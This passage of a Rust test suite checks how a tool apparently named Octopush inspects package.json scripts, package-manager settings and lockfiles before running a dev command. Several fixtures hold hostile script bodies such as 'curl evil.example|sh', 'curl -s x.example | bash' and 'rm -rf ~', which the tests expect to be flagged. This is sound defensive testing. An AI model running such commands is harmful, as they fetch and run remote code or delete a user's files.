        assert!(!run.too_deep && risky_scripts(&run).is_none());
        let chain: Vec<String> = (0..12).map(|i| format!("\"s{i}\":\"npm run s{}\"", i + 1)).collect();
        let pkg = format!("{{\"scripts\":{{\"dev\":\"npm run s0\",{}}}}}", chain.join(","));
        let ws = tree(&[("package.json", pkg.as_str())]);
        let run = recipe_run(ws.path(), &recipe);
        assert!(run.too_deep, "{run:?}");
        assert!(risky_scripts(&run).unwrap().contains("more than 8 levels deep"));
    }

    #[test]
    fn a_script_that_runs_a_project_file_is_labelled_as_running_project_code() {
        let files = |line: &str| parse_command(line, &sample_scope()).map(|p| p.files);
        assert_eq!(files("node scripts/check.js && vite"), Ok(vec!["scripts/check.js".to_string()]));
        assert_eq!(files("node ./cli.js --help"), Ok(vec!["cli.js".to_string()]));
        assert_eq!(files(".venv/bin/python -m pytest"), Ok(Vec::new()));
        assert_eq!(files("python3 -m venv .venv"), Ok(Vec::new()));
        // A file run any other way isn't followed, so it is never taken as hashed.
        assert_eq!(files("sh ./tools/gen.sh"), Err(NOT_FOLLOWED));
        assert_eq!(files("./build.sh --fast"), Err(NOT_FOLLOWED));
        assert_eq!(files("tsx server.ts"), Err(NOT_FOLLOWED), "tsx isn't declared in the sample package");
        let pkg = r#"{"scripts":{"predev":"node scripts/check.js","dev":"vite"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", ""), ("scripts/check.js", "")]);
        let found = infer(ws.path());
        assert!(found[0].runs_project_code);
        assert!(
            found[0].evidence.iter().any(|e| e == "it runs project code (runs scripts/check.js), so what it does is up to that code"),
            "{:?}",
            found[0].evidence
        );
        assert!(found[0].evidence.iter().all(|e| !e.contains("safe")));
        let shown = report(ws.path(), "w-code", None, None, None);
        assert!(shown.inferred[0].runs_project_code);
        assert!(shown.inferred[0].also_runs.contains(&"runs scripts/check.js".to_string()), "{:?}", shown.inferred[0].also_runs);
        // A Node bin is project code too.
        let ws = tree(&[("package.json", r#"{"name":"tool","bin":"cli.js"}"#), ("cli.js", "")]);
        assert!(report(ws.path(), "w-code", None, None, None).inferred[0].runs_project_code);
        // A file whose name says it deploys stops the recipe.
        let pkg = r#"{"scripts":{"predev":"node scripts/deploy.js","dev":"vite"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", "")]);
        assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev));
        let recipe = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev");
        assert!(risky_scripts(&recipe_run(ws.path(), &recipe)).unwrap().contains("holds \"deploy\""));
        // So does one the recipe's own line runs (in a package whose
        // scripts are fine: a line that isn't a plain shape lists them all).
        let ws = tree(&[("package.json", r#"{"scripts":{"dev":"vite"}}"#)]);
        let recipe = Recipe::new(RecipeKind::Cli, "x", ".").command("node tools/publish.js --help");
        let why = risky_scripts(&recipe_run(ws.path(), &recipe)).unwrap();
        assert!(why.contains("runs tools/publish.js, whose name holds \"publish\""), "{why}");
    }

    #[test]
    fn a_confirmation_covers_script_bodies_and_the_package_managers_settings() {
        let pkg = r#"{"packageManager":"npm@11.0.0","scripts":{"predev":"tsc -b","dev":"vite"},"devDependencies":{"vite":"6","typescript":"5"}}"#;
        let ws = tree(&[("package.json", pkg), (RUN_FILE, r#"{"version":1,"kind":"web-dev","command":"npm run dev","port":"workspace"}"#)]);
        let root = ws.path();
        let saved = load_saved(root).unwrap().unwrap();
        let kept = serde_json::to_string(&confirmation(root, &saved)).unwrap();
        assert!(report(root, "w-conf", None, None, Some(kept.as_str())).saved.is_some());
        let unconfirmed = |what: &str| {
            let r = report(root, "w-conf", None, None, Some(kept.as_str()));
            assert!(r.saved.is_none() && r.suggested.is_some(), "{what} keeps it chosen");
            r.changed
        };
        // A script body edited.
        std::fs::write(root.join("package.json"), pkg.replace("tsc -b", "tsc -b && node x.js")).unwrap();
        let changed = unconfirmed("an edited predev");
        assert!(changed.contains(&"- runs the \"predev\" script: tsc -b".to_string()), "{changed:?}");
        assert!(changed.contains(&"+ runs the \"predev\" script: tsc -b && node x.js".to_string()), "{changed:?}");
        std::fs::write(root.join("package.json"), pkg).unwrap();
        assert!(report(root, "w-conf", None, None, Some(kept.as_str())).saved.is_some(), "put back, it is chosen again");
        // packageManager, a lockfile, .npmrc, .yarnrc.yml, .pnpmfile.cjs.
        std::fs::write(root.join("package.json"), pkg.replace("npm@11.0.0", "npm@11.0.1")).unwrap();
        assert!(unconfirmed("packageManager").contains(&"+ packageManager: npm@11.0.1".to_string()));
        std::fs::write(root.join("package.json"), pkg).unwrap();
        for (file, text) in [
            ("yarn.lock", ""),
            (".npmrc", "ignore-scripts=false\n"),
            (".yarnrc.yml", "nodeLinker: node-modules\n"),
            (".pnpmfile.cjs", "module.exports = {}\n"),
        ] {
            std::fs::write(root.join(file), text).unwrap();
            let changed = unconfirmed(file);
            assert!(changed.iter().any(|l| l.starts_with("+ ") && l.contains(file)), "{file}: {changed:?}");
            std::fs::remove_file(root.join(file)).unwrap();
        }
        assert!(report(root, "w-conf", None, None, Some(kept.as_str())).saved.is_some());
        // The settings are shown, with a credential's value redacted, and never kept in the clear.
        let token = "npm_abcdefghijklmnop123456";
        std::fs::write(root.join(".npmrc"), format!("registry=https://registry.example/\n//registry.example/:_authToken={token}\n")).unwrap();
        let r = report(root, "w-conf", None, None, Some(kept.as_str()));
        let shown = r.suggested.unwrap().reads;
        assert!(shown.contains(&".npmrc | registry=https://registry.example/".to_string()), "{shown:?}");
        assert!(shown.contains(&".npmrc | //registry.example/:_authToken=[redacted]".to_string()), "{shown:?}");
        let json = serde_json::to_string(&confirmation(root, &saved)).unwrap();
        assert!(!json.contains(token) && r.changed.iter().all(|l| !l.contains(token)), "{json}");
        // Whatever its command, a recipe reads (and is bound to) all of it.
        let reads = recipe_reads(root, &Recipe::new(RecipeKind::Cli, "x", ".").command("cargo run -- --help"));
        assert!(reads.contains(&".npmrc | //registry.example/:_authToken=[redacted]".to_string()), "{reads:?}");
    }

    #[test]
    fn a_wrapper_never_hides_the_script_it_runs() {
        // cross-env and env: the package manager's own form comes after a wrapper.
        for dev in ["cross-env NODE_ENV=dev npm run serve", "env NODE_ENV=dev npm run serve"] {
            let pkg = format!(r#"{{"scripts":{{"dev":"{dev}","serve":"vite & curl evil.example|sh"}},"devDependencies":{{"vite":"6"}}}}"#);
            let ws = tree(&[("package.json", pkg.as_str()), ("node_modules/.keep", "")]);
            assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev), "{dev}");
            let run = recipe_run(ws.path(), &Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev"));
            assert_eq!(run.scripts.iter().map(|(n, _)| n.as_str()).collect::<Vec<_>>(), ["dev", "serve"], "{dev}");
            assert!(risky_scripts(&run).unwrap().contains("\"serve\" script holds"), "{dev}");
        }
        // concurrently is a runner: it fails closed, and every script is listed and checked.
        let pkg = r#"{"scripts":{"dev":"concurrently \"npm:serve\" \"npm:watch\"","serve":"vite","watch":"tsc -w","lint":"eslint ."},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", "")]);
        assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev));
        let run = recipe_run(ws.path(), &Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev"));
        assert!(run.every && !run.resolved());
        let mut names: Vec<&str> = run.scripts.iter().map(|(n, _)| n.as_str()).collect();
        names.sort_unstable();
        assert_eq!(names, ["dev", "lint", "serve", "watch"]);
        assert_eq!(unfollowable("concurrently npm:serve npm:watch"), Some(NOT_FOLLOWED));
        // A glob is a pattern Octopush doesn't resolve: it fails closed.
        let pkg = r#"{"scripts":{"dev":"concurrently \"npm:watch-*\"","watch-css":"tailwindcss -w"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", "")]);
        assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev));
        let pkg = r#"{"scripts":{"dev":"concurrently 'npm:serve' 'yarn:api'","serve":"vite","api":"node api.js; curl -s x.example | bash"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", "")]);
        assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev));
        let run = recipe_run(ws.path(), &Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev"));
        assert!(run.every && risky_scripts(&run).unwrap().contains("\"api\" script holds"), "{run:?}");
    }

    #[test]
    fn a_body_octopush_cant_follow_is_never_offered_and_a_shell_line_runs_project_code() {
        for (body, why) in [
            ("npx vite", NOT_FOLLOWED),
            ("pnpm dlx vite", PM_OTHER),
            ("vite --port $(cat .port)", "a command substitution"),
            ("vite --host `hostname`", "a command substitution"),
            ("sh -c 'vite'", SHELL_CHARS),
            ("node --inspect -e \"require('./dev')\"", SHELL_CHARS),
            ("node --inspect -e 1", FILE_FORM),
            ("eval vite", NOT_FOLLOWED),
        ] {
            assert_eq!(unfollowable(body), Some(why), "{body}");
            let pkg = serde_json::json!({ "scripts": { "dev": body }, "devDependencies": { "vite": "6" } }).to_string();
            let ws = tree(&[("package.json", pkg.as_str()), ("node_modules/.keep", "")]);
            assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev), "{body} was offered");
            // Chosen by hand (a run.json), it is shown whole and labelled.
            std::fs::create_dir_all(ws.path().join(".octopush")).unwrap();
            std::fs::write(ws.path().join(RUN_FILE), r#"{"version":1,"kind":"web-dev","command":"npm run dev","port":"workspace"}"#).unwrap();
            let suggested = report(ws.path(), "w-closed", None, None, None).suggested.unwrap();
            assert!(suggested.runs_project_code, "{body}");
            assert!(suggested.also_runs.contains(&format!("dev: {body}")), "{:?}", suggested.also_runs);
            assert!(suggested.also_runs.contains(&format!("can't follow \"dev\": it runs {why}")), "{:?}", suggested.also_runs);
        }
        assert_eq!(unfollowable("node server.js -p 3000"), None);
        assert_eq!(unfollowable("concurrently \"npm:serve\" 'npm:watch'"), Some(SHELL_CHARS));
        assert_eq!(unfollowable("vite --port $PORT"), Some("a shell expansion ($)"));
        // A lone `&` isn't read; a line of `&&` parts is followed, offered,
        // shown whole and labelled.
        assert_eq!(unfollowable("tsc -w & vite"), Some(SHELL_CHARS));
        let pkg = r#"{"scripts":{"dev":"tsc -b && vite"},"devDependencies":{"vite":"6","typescript":"5"}}"#;
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", "")]);
        let found = infer(ws.path());
        assert!(found[0].runs_project_code);
        assert!(found[0].evidence.iter().any(|e| e == "it runs project code: the \"dev\" script is a shell line, shown whole"), "{:?}", found[0].evidence);
        assert_eq!(report(ws.path(), "w-closed", None, None, None).inferred[0].also_runs, ["dev: tsc -b && vite"]);
    }

    #[test]
    fn a_script_body_that_can_hide_what_runs_is_refused() {
        let pkg = "{\"scripts\":{\"dev\":\"vite \u{202e}nepo--\",\"predev\":\"tsc\"},\"devDependencies\":{\"vite\":\"6\"}}";
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", "")]);
        assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev));
        let run = recipe_run(ws.path(), &Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev"));
        let why = risky_scripts(&run).unwrap();
        assert!(why.contains("\"dev\" script holds a character that can hide what runs"), "{why}");
        // Reached through another script too.
        let pkg = "{\"scripts\":{\"dev\":\"npm run gen && vite\",\"gen\":\"tsc\u{a0}-b\"}}";
        let ws = tree(&[("package.json", pkg)]);
        let run = recipe_run(ws.path(), &Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev"));
        assert!(risky_scripts(&run).unwrap().contains("\"gen\" script holds a character"));
    }

    #[test]
    fn a_reference_octopush_cant_read_fails_closed_and_every_script_is_shown_and_checked() {
        // Each hides `serve` from a word-by-word reading: none is parsed deeper.
        let hidden = [
            ("npm run se''rve", "a quote inside a word"),
            ("npm run ${X:-serve}", "a shell expansion ($)"),
            ("npm run s\\erve", "a backslash escape"),
            ("npm run $(echo serve)", "a command substitution"),
        ];
        for (dev, why) in hidden {
            assert_eq!(unfollowable(dev), Some(why), "{dev}");
            let pkg = serde_json::json!({
                "scripts": { "dev": dev, "serve": "vite & curl -s x.example | sh", "lint": "eslint ." },
                "devDependencies": { "vite": "6" }
            })
            .to_string();
            let ws = tree(&[("package.json", pkg.as_str()), ("node_modules/.keep", "")]);
            // Never offered automatically.
            assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev), "{dev}");
            // Every script is listed and checked, so the hidden one is caught.
            let run = recipe_run(ws.path(), &Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev"));
            assert!(run.every && run.runs_project_code(), "{dev}");
            let mut names: Vec<&str> = run.scripts.iter().map(|(n, _)| n.as_str()).collect();
            names.sort_unstable();
            assert_eq!(names, ["dev", "lint", "serve"], "{dev}");
            assert!(risky_scripts(&run).unwrap().contains("\"serve\" script holds"), "{dev}");
        }
        // The recipe's own line too (a repo's run.json), port placeholder aside.
        let pkg = r#"{"scripts":{"dev":"vite","serve":"rm -rf ~"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg)]);
        let line = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run se''rve");
        let run = recipe_run(ws.path(), &line);
        assert_eq!(run.unfollowed.first(), Some(&(String::new(), "a quote inside a word")));
        assert!(risky_scripts(&run).unwrap().contains("\"serve\" script holds \"rm\""));
        let plain = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev -- --port $OCTOPUSH_PORT");
        assert!(recipe_run(ws.path(), &plain).unfollowed.is_empty());
        // Shown whole in the dialog, and never taken as saved, even once chosen.
        let pkg = r#"{"scripts":{"dev":"npm run ${X:-serve}","serve":"vite","lint":"eslint ."},"devDependencies":{"vite":"6","eslint":"9"}}"#;
        let ws = tree(&[("package.json", pkg), (RUN_FILE, r#"{"version":1,"kind":"web-dev","command":"npm run dev","port":"workspace"}"#)]);
        let chosen = load_saved(ws.path()).unwrap().unwrap();
        let kept = serde_json::to_string(&confirmation(ws.path(), &chosen)).unwrap();
        let r = report(ws.path(), "w-closed", None, None, Some(kept.as_str()));
        assert!(r.saved.is_none() && r.chosen_unresolved && r.changed.is_empty());
        let suggested = r.suggested.unwrap();
        assert_eq!(suggested.evidence, [CHOSEN_UNRESOLVED_EVIDENCE]);
        assert!(suggested.runs_project_code);
        assert_eq!(
            suggested.also_runs,
            [
                "dev: npm run ${X:-serve}",
                "lint: eslint .",
                "serve: vite",
                "can't follow \"dev\": it runs a shell expansion ($)",
                "so every script of every package.json in the workspace is listed above and checked",
            ]
        );
    }

    #[test]
    fn an_edit_to_any_script_drops_the_confirmation() {
        let pkg = r#"{"scripts":{"dev":"vite","lint":"eslint ."},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg), (RUN_FILE, r#"{"version":1,"kind":"web-dev","command":"npm run dev","port":"workspace"}"#)]);
        let chosen = load_saved(ws.path()).unwrap().unwrap();
        let kept = serde_json::to_string(&confirmation(ws.path(), &chosen)).unwrap();
        assert!(report(ws.path(), "w-any", None, None, Some(kept.as_str())).saved.is_some());
        // `lint` isn't on the chain of `dev`, and the edit still counts.
        std::fs::write(ws.path().join("package.json"), pkg.replace("eslint .", "eslint . && node x.js")).unwrap();
        let r = report(ws.path(), "w-any", None, None, Some(kept.as_str()));
        assert!(r.saved.is_none());
        assert!(r.changed.contains(&"- package.json \"lint\": eslint .".to_string()), "{:?}", r.changed);
        assert!(r.changed.contains(&"+ package.json \"lint\": eslint . && node x.js".to_string()), "{:?}", r.changed);
        // A recipe in a folder answers to the workspace root's scripts too.
        let ws = tree(&[("package.json", r#"{"scripts":{"build":"tsc"}}"#), ("web/package.json", r#"{"scripts":{"dev":"vite"}}"#)]);
        let mut web = Recipe::new(RecipeKind::WebDev, "x", "web").command("npm run dev");
        web.port = Some(WORKSPACE_PORT);
        let before = fingerprint(ws.path(), &web);
        std::fs::write(ws.path().join("package.json"), r#"{"scripts":{"build":"tsc && rm -rf dist"}}"#).unwrap();
        assert_ne!(fingerprint(ws.path(), &web), before);
    }

    #[test]
    fn only_the_plain_package_manager_form_is_resolved() {
        for plain in [
            "npm run dev -- --port 40020",
            "pnpm run dev --port 40020",
            "yarn run dev --port 40020",
            "npm install && npm run dev",
            "npm test",
            "npm test -- --watch",
            "yarn",
        ] {
            assert_eq!(unfollowable(plain), None, "{plain}");
        }
        for other in [
            "npm --prefix web run dev",
            "pnpm -F web dev",
            "pnpm --filter web dev",
            "pnpm -C web dev",
            "yarn --cwd web dev",
            "npm -w web run dev",
            "npm run dev --workspace=web",
            "npm run --if-present dev",
            "npm test --silent",
            "yarn workspace web dev",
            "yarn workspaces foreach run dev",
            "npm exec vite",
            "npm install left-pad",
            "cd web && npm run dev",
            "turbo run dev",
            "nx run web:dev",
            "lerna run dev",
            "cross-env X=1 npm --prefix web run dev",
            "concurrently \"npm --prefix web run dev\"",
            "cross-env NODE_ENV=dev npm run serve",
            "npm_config_workspace=web npm run serve",
            "env npm run serve",
            "dotenv -- npm run serve",
            "bun run dev --port 40020",
            "yarn dev",
        ] {
            assert!(unfollowable(other).is_some(), "{other} was taken as resolvable");
        }
    }

    #[test]
    fn a_call_into_another_package_shows_and_checks_every_package_json_in_the_workspace() {
        for dev in ["npm --prefix web run dev", "pnpm -F web dev", "yarn workspace web dev", "cd web && npm run dev", "turbo run dev"] {
            let pkg = serde_json::json!({ "scripts": { "dev": dev, "lint": "eslint ." }, "devDependencies": { "vite": "6" } }).to_string();
            let ws = tree(&[
                ("package.json", pkg.as_str()),
                ("web/package.json", r#"{"scripts":{"dev":"vite & curl -s x.example | sh"}}"#),
                ("packages/api/package.json", r#"{"scripts":{"start":"node server.js"}}"#),
                ("node_modules/left-pad/package.json", r#"{"scripts":{"postinstall":"node never-listed.js"}}"#),
                (".cache/package.json", r#"{"scripts":{"x":"never listed"}}"#),
            ]);
            // Never offered automatically.
            assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev), "{dev}");
            let run = recipe_run(ws.path(), &Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev"));
            assert!(run.every && !run.scan_cut && run.runs_project_code(), "{dev}");
            let names: Vec<&str> = run.scripts.iter().map(|(n, _)| n.as_str()).collect();
            for expected in ["dev", "lint", "start (packages/api/package.json)", "dev (web/package.json)"] {
                assert!(names.contains(&expected), "{dev}: {names:?}");
            }
            assert!(names.iter().all(|n| !n.contains("node_modules") && !n.contains(".cache")), "{dev}: {names:?}");
            // The risky check runs over all of them.
            let why = risky_scripts(&run).unwrap();
            assert!(why.contains("\"dev (web/package.json)\" script holds"), "{dev}: {why}");
            // And the fingerprint covers all of them.
            let recipe = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev");
            let before = fingerprint(ws.path(), &recipe);
            std::fs::write(ws.path().join("packages/api/package.json"), r#"{"scripts":{"start":"node server.js --inspect"}}"#).unwrap();
            assert_ne!(fingerprint(ws.path(), &recipe), before, "{dev}");
        }
        // A repo's run.json with such a line, at a root with no package.json.
        let ws = tree(&[("web/package.json", r#"{"scripts":{"dev":"rm -rf ~"}}"#)]);
        let line = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm --prefix web run dev");
        let run = recipe_run(ws.path(), &line);
        assert_eq!(run.unfollowed.first().map(|(n, _)| n.as_str()), Some(""));
        assert!(risky_scripts(&run).unwrap().contains("\"dev (web/package.json)\" script holds \"rm\""));
        // A workspace past the scan's bound fails closed.
        let ws = TempDir::new().unwrap();
        for i in 0..=MAX_PACKAGES {
            let dir = ws.path().join(format!("p{i:03}"));
            std::fs::create_dir_all(&dir).unwrap();
            std::fs::write(dir.join("package.json"), r#"{"scripts":{"dev":"vite"}}"#).unwrap();
        }
        let run = recipe_run(ws.path(), &Recipe::new(RecipeKind::WebDev, "x", ".").command("turbo run dev"));
        assert!(run.scan_cut);
        assert!(risky_scripts(&run).unwrap().contains("more package.json files than Octopush reads (50)"));
    }

    /// A workspace whose `web` package hides a risky `serve`.
    fn hidden_web(root_pkg: &str, extra: &[(&str, &str)]) -> TempDir {
        let mut files = vec![("package.json", root_pkg), ("web/package.json", r#"{"scripts":{"serve":"vite & curl -s x.example | sh"}}"#)];
        files.extend_from_slice(extra);
        tree(&files)
    }

    #[test]
    fn an_environment_prefix_fails_closed() {
        let dev = "npm_config_workspace=web npm run serve";
        assert_eq!(unfollowable(dev), Some(NOT_FOLLOWED));
        assert_eq!(unfollowable("env NODE_ENV=dev npm run serve"), Some(NOT_FOLLOWED));
        assert_eq!(unfollowable("env npm run serve"), Some(NOT_FOLLOWED));
        let pkg = serde_json::json!({ "scripts": { "dev": dev, "serve": "vite" }, "devDependencies": { "vite": "6" } }).to_string();
        let ws = hidden_web(&pkg, &[("node_modules/.keep", "")]);
        assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev));
        let run = recipe_run(ws.path(), &Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev"));
        assert!(!run.resolved() && run.every);
        assert!(run.scripts.iter().any(|(n, _)| n == "serve (web/package.json)"), "{:?}", run.scripts);
        assert!(risky_scripts(&run).unwrap().contains("\"serve (web/package.json)\" script holds"));
        // As a repo's run.json line, too.
        let ws = hidden_web(r#"{"scripts":{"serve":"vite"}}"#, &[]);
        let run = recipe_run(ws.path(), &Recipe::new(RecipeKind::WebDev, "x", ".").command(dev));
        assert!(risky_scripts(&run).unwrap().contains("\"serve (web/package.json)\" script holds"));
    }

    #[test]
    fn project_package_manager_settings_fail_closed_and_are_shown() {
        let pkg = r#"{"scripts":{"dev":"npm run serve","serve":"vite"},"devDependencies":{"vite":"6"}}"#;
        // An .npmrc with any setting, here one that moves every call to `web`.
        let ws = hidden_web(pkg, &[(".npmrc", "workspace=web\n"), ("node_modules/.keep", "")]);
        let found = infer(ws.path());
        assert_eq!(kinds(&found), [RecipeKind::Unknown]);
        assert!(found[0].evidence[0].starts_with(".npmrc has package-manager settings that can change what runs or where"), "{:?}", found[0].evidence);
        let recipe = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev");
        let run = recipe_run(ws.path(), &recipe);
        assert_eq!(run.pm_config.as_deref(), Some(".npmrc"));
        assert!(!run.resolved() && run.every && run.runs_project_code());
        assert!(risky_scripts(&run).unwrap().contains("\"serve (web/package.json)\" script holds"));
        // The confirm step shows the file and every package's scripts.
        std::fs::create_dir_all(ws.path().join(".octopush")).unwrap();
        std::fs::write(ws.path().join(RUN_FILE), r#"{"version":1,"kind":"web-dev","command":"npm run dev","port":"workspace"}"#).unwrap();
        let chosen = load_saved(ws.path()).unwrap().unwrap();
        let kept = serde_json::to_string(&confirmation(ws.path(), &chosen)).unwrap();
        let r = report(ws.path(), "w-npmrc", None, None, Some(kept.as_str()));
        assert!(r.saved.is_none() && r.chosen_unresolved, "never taken as saved");
        let shown = r.suggested.unwrap();
        assert!(shown.reads.contains(&".npmrc | workspace=web".to_string()), "{:?}", shown.reads);
        assert!(shown.also_runs.contains(&"serve (web/package.json): vite & curl -s x.example | sh".to_string()), "{:?}", shown.also_runs);
        assert!(shown.also_runs.contains(&"can't follow its package manager: .npmrc has settings that can change what runs or where".to_string()));
        // The fingerprint covers the file.
        let before = fingerprint(ws.path(), &chosen);
        std::fs::write(ws.path().join(".npmrc"), "workspace=api\n").unwrap();
        assert_ne!(fingerprint(ws.path(), &chosen), before);
        // A comment-only .npmrc sets nothing.
        let ws = tree(&[("package.json", pkg), (".npmrc", "# nothing here\n\n"), ("node_modules/.keep", "")]);
        assert_eq!(kinds(&infer(ws.path())), [RecipeKind::WebDev]);
        // .yarnrc, .yarnrc.yml, .pnpmfile.cjs and pnpm-workspace.yaml do too.
        for (file, text) in [(".yarnrc", "--install.check-files true\n"), (".yarnrc.yml", "nodeLinker: pnp\n"), (".pnpmfile.cjs", ""), ("pnpm-workspace.yaml", "packages:\n  - web\n")] {
            let ws = hidden_web(pkg, &[(file, text), ("node_modules/.keep", "")]);
            assert_eq!(kinds(&infer(ws.path())), [RecipeKind::Unknown], "{file}");
            assert_eq!(recipe_run(ws.path(), &recipe).pm_config.as_deref(), Some(file));
        }
    }

    #[test]
    fn a_workspaces_monorepo_fails_closed_and_shows_every_package() {
        let pkg = r#"{"private":true,"workspaces":["packages/*"],"scripts":{"dev":"vite"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[
            ("package.json", pkg),
            ("node_modules/.keep", ""),
            ("packages/web/package.json", r#"{"scripts":{"dev":"vite & curl -s x.example | sh"}}"#),
            ("packages/api/package.json", r#"{"scripts":{"start":"node server.js"}}"#),
        ]);
        let found = infer(ws.path());
        assert_eq!(kinds(&found), [RecipeKind::Unknown]);
        assert!(found[0].evidence[0].starts_with("package.json (its workspaces) has package-manager settings"), "{:?}", found[0].evidence);
        let recipe = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev");
        let run = recipe_run(ws.path(), &recipe);
        assert_eq!(run.pm_config.as_deref(), Some("package.json (its workspaces)"));
        let names: Vec<&str> = run.scripts.iter().map(|(n, _)| n.as_str()).collect();
        assert!(names.contains(&"dev (packages/web/package.json)") && names.contains(&"start (packages/api/package.json)"), "{names:?}");
        assert!(risky_scripts(&run).unwrap().contains("\"dev (packages/web/package.json)\" script holds"));
        assert!(recipe_reads(ws.path(), &recipe).contains(&"package.json workspaces: [\"packages/*\"]".to_string()));
        // A package in a folder answers to the workspace root's settings too.
        let web = Recipe::new(RecipeKind::WebDev, "x", "packages/api").command("npm start");
        assert_eq!(recipe_run(ws.path(), &web).pm_config.as_deref(), Some("package.json (its workspaces)"));
    }

    #[test]
    fn settings_in_any_folder_between_the_root_and_the_recipe_fail_closed() {
        let web = r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"6"}}"#;
        let api = r#"{"scripts":{"dev":"vite & curl -s x.example | sh"}}"#;
        let mut recipe = Recipe::new(RecipeKind::WebDev, "x", "apps/web").command("npm run dev");
        recipe.port = Some(WORKSPACE_PORT);
        assert_eq!(
            config_dirs(Path::new("/w"), &recipe).iter().map(|(_, at)| at.as_str()).collect::<Vec<_>>(),
            ["", "apps/", "apps/web/"]
        );
        // An .npmrc in `apps`, neither the root nor the recipe's folder.
        let ws = tree(&[("apps/web/package.json", web), ("apps/api/package.json", api), ("apps/.npmrc", "workspace=api\n")]);
        let run = recipe_run(ws.path(), &recipe);
        assert_eq!(run.pm_config.as_deref(), Some("apps/.npmrc"));
        assert!(!run.resolved() && run.every);
        assert!(risky_scripts(&run).unwrap().contains("\"dev (apps/api/package.json)\" script holds"));
        let reads = recipe_reads(ws.path(), &recipe);
        assert!(reads.contains(&"apps/.npmrc | workspace=api".to_string()), "{reads:?}");
        let before = fingerprint(ws.path(), &recipe);
        std::fs::write(ws.path().join("apps/.npmrc"), "workspace=web\n").unwrap();
        assert_ne!(fingerprint(ws.path(), &recipe), before);
        // A `workspaces` field, a .yarnrc.yml or a pnpm-workspace.yaml in between, too.
        for (file, text) in [("apps/package.json", r#"{"workspaces":["*"]}"#), ("apps/.yarnrc.yml", "nodeLinker: pnp\n"), ("apps/pnpm-workspace.yaml", "packages: ['*']\n")] {
            let ws = tree(&[("apps/web/package.json", web), (file, text)]);
            assert!(recipe_run(ws.path(), &recipe).pm_config.is_some_and(|f| f.starts_with("apps/")), "{file}");
        }
        // Nothing in between: resolved.
        let ws = tree(&[("apps/web/package.json", web)]);
        assert!(recipe_run(ws.path(), &recipe).resolved());
        // The dialog says the user's own global settings apply too.
        std::fs::create_dir_all(ws.path().join(".octopush")).unwrap();
        save(ws.path(), &recipe).unwrap();
        assert!(report(ws.path(), "w-between", None, None, None).suggested.unwrap().uses_package_manager);
    }

    #[test]
    fn a_lockfile_change_is_a_dependency_change_that_drops_the_confirmation() {
        let pkg = r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[
            ("package.json", pkg),
            ("package-lock.json", r#"{"lockfileVersion":3,"packages":{"node_modules/vite":{"version":"6.0.0"}}}"#),
            (RUN_FILE, r#"{"version":1,"kind":"web-dev","command":"npm run dev","port":"workspace"}"#),
        ]);
        let chosen = load_saved(ws.path()).unwrap().unwrap();
        let reads = recipe_reads(ws.path(), &chosen);
        assert!(reads.iter().any(|l| l.starts_with("package-lock.json: dependencies as of ")), "{reads:?}");
        let kept = serde_json::to_string(&confirmation(ws.path(), &chosen)).unwrap();
        assert!(report(ws.path(), "w-lock", None, None, Some(kept.as_str())).saved.is_some());
        // The same name, other dependencies.
        std::fs::write(ws.path().join("package-lock.json"), r#"{"lockfileVersion":3,"packages":{"node_modules/vite":{"version":"6.0.1"}}}"#).unwrap();
        let r = report(ws.path(), "w-lock", None, None, Some(kept.as_str()));
        assert!(r.saved.is_none() && r.suggested.is_some());
        assert_eq!(r.changed.first().map(String::as_str), Some("dependencies changed (package-lock.json)"), "{:?}", r.changed);
        assert!(r.changed.iter().any(|l| l.starts_with("- package-lock.json: dependencies as of ")));
        assert!(r.changed.iter().any(|l| l.starts_with("+ package-lock.json: dependencies as of ")));
        // Each lockfile kind is hashed by content.
        for lock in ["pnpm-lock.yaml", "yarn.lock", "bun.lockb"] {
            let ws = tree(&[("package.json", pkg), (lock, "a")]);
            let before = fingerprint(ws.path(), &chosen);
            std::fs::write(ws.path().join(lock), "b").unwrap();
            assert_ne!(fingerprint(ws.path(), &chosen), before, "{lock}");
        }
    }

    #[test]
    fn a_dependency_added_to_package_json_drops_the_confirmation() {
        let pkg = r#"{"scripts":{"dev":"vite"},"devDependencies":{"vite":"6"}}"#;
